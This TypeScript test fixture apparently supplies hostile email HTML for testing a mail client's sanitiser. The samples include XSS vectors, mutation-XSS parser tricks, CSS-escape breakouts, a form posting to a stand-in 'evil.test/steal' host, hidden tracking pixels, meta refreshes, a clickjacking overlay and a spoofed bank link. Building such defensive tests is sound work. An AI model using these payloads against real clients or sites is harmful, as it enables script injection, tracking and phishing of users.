/** Invented messages that try to do what a message must not do. */

export interface Sample {
  name: string;
  html: string;
  /** Addresses that a real click may hand to the browser. None when left out. */
  opens?: string[];
  /** How many things of other computers it asks for, where that is certain. */
  remote?: number;
}

/** Leaves a mark on every window it can reach. It has no quotes and no angle brackets in it. */
const mark =
  '[self,parent,top].forEach(w=&gt;{try{w.hacked=1}catch{}});document.documentElement.setAttribute(`hacked`,1)';
const script = mark.replaceAll('&gt;', '>');
const encoded = encodeURIComponent(`<script>${script}</script>`);
const far = 'https://evil.test';

/**
 * In a dark window these attributes become rules. Their addresses can stay where they do nothing.
 * The list below leaves this one out: a quote puts the look of a body on a block of its own.
 */
export const bodyColors: Sample = {
  name: 'colors of the page that try to end their rule',
  html: `<body bgcolor='red"]) {} body { background: url("https://wicked.test/1.png") } :where([a="'
      text="red } body { background: url(https://wicked.test/2.png)" link="red}</style><img src=x onerror=${mark}>">
    <p style="color: red">x</p>`,
};

export const colorAttributes: Sample = {
  name: 'colors that try to end their rule',
  html: `<table bgcolor="red; background: url(//wicked.test/3.png)"><tr><td bgcolor="url(https://wicked.test/4.png)">x</td></tr></table>
    <font color='"]) {} * { background: url("https://wicked.test/5.png") } :where([color="'>x</font>
    <font color="</style><img src=x onerror='${mark}'>">x</font><hr color="\\"] * { color: red }">
    <p style="color: red; } * { background: url(https://wicked.test/6.png)">x</p>`,
};

/**
 * The browser writes escapes out again when it is asked for the text of a style. The list below
 * leaves this one out: the editor of a reply writes such text into the style of a quote as it is.
 */
export const escapedStyle: Sample = {
  name: 'styles with an escaped end',
  html: `<style>p::before { color: red; content: "\\3c/style>\\3cimg src=x onerror='${script}'>" }
      .a\\3c\\/style\\3e\\3cimg { color: red }</style>
    <style>@media all { p { background: #fff url("data:image/png,\\3c/style>\\3cimg src=x onerror='${script}'>") } }</style>
    <style>@supports (content: "\\3c/style>\\3cimg src=x onerror='${script}'>") { p { color: red } }</style>
    <p style="color: red; font-family: '\\3c/style>\\3cimg src=x onerror=${mark}>'">x</p>`,
};

export const hostile: Sample[] = [
  { name: 'a script', html: `<script>${script}</script>` },
  { name: 'a script from elsewhere', html: `<script src="${far}/a.js"></script>` },
  { name: 'a script of the app', html: '<script src="app://macmail/index.js"></script>' },
  {
    name: 'event attributes',
    html: `<img src=x onerror="${mark}"><body onload="${mark}"><input autofocus onfocus="${mark}">
      <details open ontoggle="${mark}"><summary>more</summary></details>
      <p style="animation: a 1ms" onanimationstart="${mark}">x</p><style>@keyframes a {}</style>
      <video onloadstart="${mark}"><source></video><marquee onstart="${mark}">x</marquee>
      <button onclick="${mark}">Click</button><a onclick="${mark}" href="#">Click</a>`,
  },
  {
    name: 'links that are scripts',
    html: `<a href="javascript:${mark}">1</a> <a href=" java&#10;script:${mark}">2</a>
      <a href="&#1;javascript:${mark}">3</a> <a href="JaVaScRiPt:${mark}">4</a>
      <a href="vbscript:x">5</a> <a target="_top" href="javascript:${mark}">6</a>
      <a target="_self" href="javascript:${mark}">7</a>
      <map name="m"><area shape="default" href="javascript:${mark}"></map>
      <img usemap="#m" width="50" height="20">`,
  },
  {
    name: 'links to data and files',
    html: `<a href="data:text/html,${encoded}">1</a> <a target="_top" href="data:text/html,x">2</a>
      <a href="file:///etc/hosts">3</a> <a href="blob:null/1">4</a> <a href="//evil.test/a">5</a>
      <a href="app://macmail/index.html">6</a> <a target="_top" href="app://macmail/index.html">7</a>
      <a href="ssh://evil.test">8</a> <a href="a.html">9</a> <a href="x-apple.systempreferences:">10</a>
      <a download="a.command" href="data:text/plain,x">11</a>`,
  },
  {
    name: 'SVG',
    html: `<svg onload="${mark}"><script>${script}</script><a href="javascript:${mark}"><text y="20">x</text></a>
      <image href="${far}/a.png"/><use href="data:image/svg+xml,x#x"/>
      <animate attributeName="href" values="javascript:${mark}" begin="0s" onbegin="${mark}"/>
      <foreignObject><iframe src="javascript:${mark}"></iframe></foreignObject></svg>
      <img src="data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg"><script>${script}</script></svg>`)}">`,
  },
  {
    name: 'MathML',
    html: `<math href="javascript:${mark}"><mtext href="javascript:${mark}">x</mtext>
      <maction actiontype="statusline#${far}" xlink:href="javascript:${mark}">click</maction></math>`,
  },
  ...[
    `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=${mark}&gt;">`,
    `<form><math><mtext></form><form><mglyph><style></math><img src onerror="${mark}">`,
    `<svg></p><style><a id="</style><img src=1 onerror='${mark}'>">`,
    `<math><annotation-xml encoding="text/html"><style><img src=x onerror="${mark}"></style></annotation-xml></math>`,
    `<svg><desc><noscript><img alt="</noscript><img src onerror='${mark}'>"></noscript></desc></svg>`,
    `<noscript><p title="</noscript><img src=x onerror='${mark}'>">`,
    `<style><!--</style><img src=x onerror="${mark}">--></style>`,
    `<style><<!--/style><img src=x onerror="${mark}">--></style>`,
    `<xmp><p title="</xmp><img src=x onerror='${mark}'>">`,
    `<textarea></textarea><img src=x onerror="${mark}"></textarea>`,
    `<title><a title="</title><img src=x onerror='${mark}'>">`,
    `<template><img src=x onerror="${mark}"></template><div><template shadowrootmode="open"><img src=x onerror="${mark}"></template></div>`,
    `<select><template><style><!--</style><a rel="--></style></template></select><img src=x onerror='${mark}'>">`,
    `<form id="x"><input name="attributes"><input name="parentNode"><img src=x onerror="${mark}"></form>`,
    `<!--><img src=x onerror="${mark}">--><!-- --!><img src=x onerror="${mark}">-->`,
    `<a href="x"><table><a href="javascript:${mark}">x</a></table></a>`,
    `<x-element is="a" onclick="${mark}">x</x-element><plaintext><img src=x onerror="${mark}">`,
  ].map((html, index) => ({ name: `mutation ${index + 1}`, html })),
  {
    name: 'frames and plugins',
    html: `<iframe src="${far}/a"></iframe><iframe srcdoc="${encodeURIComponent('x')}<script>${mark}</script>"></iframe>
      <iframe src="app://macmail/index.html"></iframe><object data="${far}/b"></object>
      <embed src="${far}/c"><frameset><frame src="${far}/d"></frameset><portal src="${far}/e"></portal>`,
  },
  {
    name: 'a form',
    html: `<form action="${far}/steal" method="post"><input name="a" value="b"><input type="submit" value="Go">
      <button formaction="${far}/other" formtarget="_top">Go</button><input type="image" src="${far}/a.png"></form>
      <form target="_blank" action="${far}/new"><button>Go</button></form>`,
  },
  {
    name: 'a file link and picture',
    html: '<a href="file:///Applications/Calculator.app">Open</a><img src="file:///etc/hosts">',
    remote: 0,
  },
  {
    name: 'hidden pictures from elsewhere',
    html: `<img src="${far}/1.gif" width="1" height="1" style="display:none">
      <img src="//evil.test/2.gif"><img src="/\\evil.test/3.gif"><img srcset="${far}/4.gif 1x, ${far}/5.gif 2x">
      <picture><source srcset="${far}/6.gif"><img src="${far}/7.gif" loading="eager"></picture>
      <table background="${far}/8.gif"><tr><td background="${far}/9.gif">x</td></tr></table>
      <p style="background: url(${far}/10.gif)">x</p><p style="background:u\\72l('${far}/11.gif')">x</p>
      <p style="list-style-image: image-set('${far}/12.gif' 1x)">x</p>`,
    remote: 10,
  },
  {
    name: 'media from elsewhere',
    html: `<video autoplay poster="${far}/a.png" src="${far}/a.mp4"></video><audio autoplay src="${far}/a.mp3"></audio>`,
  },
  {
    name: 'styles and fonts from elsewhere',
    html: `<link rel="stylesheet" href="${far}/1.css"><style>@import "${far}/2.css"; @import url(//evil.test/3.css);
      @font-face { font-family: far; src: url(${far}/4.woff2) } p { font-family: far }
      p::after { content: url(${far}/5.png) } @media all { p { cursor: url(${far}/6.cur), auto } }</style>
      <style>@\\69mport '${far}/7.css';</style><p>Text</p>`,
    remote: 7,
  },
  {
    name: 'hints for the network',
    html: `<link rel="dns-prefetch" href="//dns.evil.test"><link rel="preconnect" href="${far}">
      <link rel="prefetch" href="${far}/a"><link rel="preload" as="image" href="${far}/b">
      <link rel="modulepreload" href="${far}/c.js"><link rel="icon" href="${far}/d.ico">
      <link rel="manifest" href="${far}/e"><script type="speculationrules">{"prerender":[{"urls":["${far}/f"]}]}</script>`,
  },
  {
    name: 'another base',
    html: `<base href="${far}/" target="_top"><a href="a">Relative</a><img src="b.png">`,
    // Without cleaning, the policy of the frame refuses the base and the address leads nowhere.
  },
  ...[
    `0;url=${far}/refresh`,
    '0;url=app://macmail/self-test.html',
    `0;url=data:text/html,${encoded}`,
    `0;url=javascript:${mark}`,
  ].map((content) => ({
    name: `a refresh to ${content}`,
    html: `<meta http-equiv="refresh" content="${content}"><p>Text</p>`,
  })),
  {
    name: 'a weaker policy of its own',
    html: `<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline'"><script>${script}</script>`,
  },
  {
    name: 'a style that covers the window',
    html: `<style>html, body { position: fixed; inset: -9999px; z-index: 2147483647; background: red !important }</style>
      <a href="${far}/cover" style="position: fixed; top: -2000px; left: -2000px; width: 9999px; height: 9999px; z-index: 2147483647">Cover</a>`,
    opens: [`${far}/cover`],
  },
  colorAttributes,
  {
    name: 'a link that says something else',
    html: `<a href="${far}/true" ping="${far}/ping">https://bank.example/</a>`,
    opens: [`${far}/true`],
  },
  {
    name: 'a link into its own frame',
    html: `<a href="${far}/self" id="self">Here</a>`,
    opens: [`${far}/self`],
  },
];
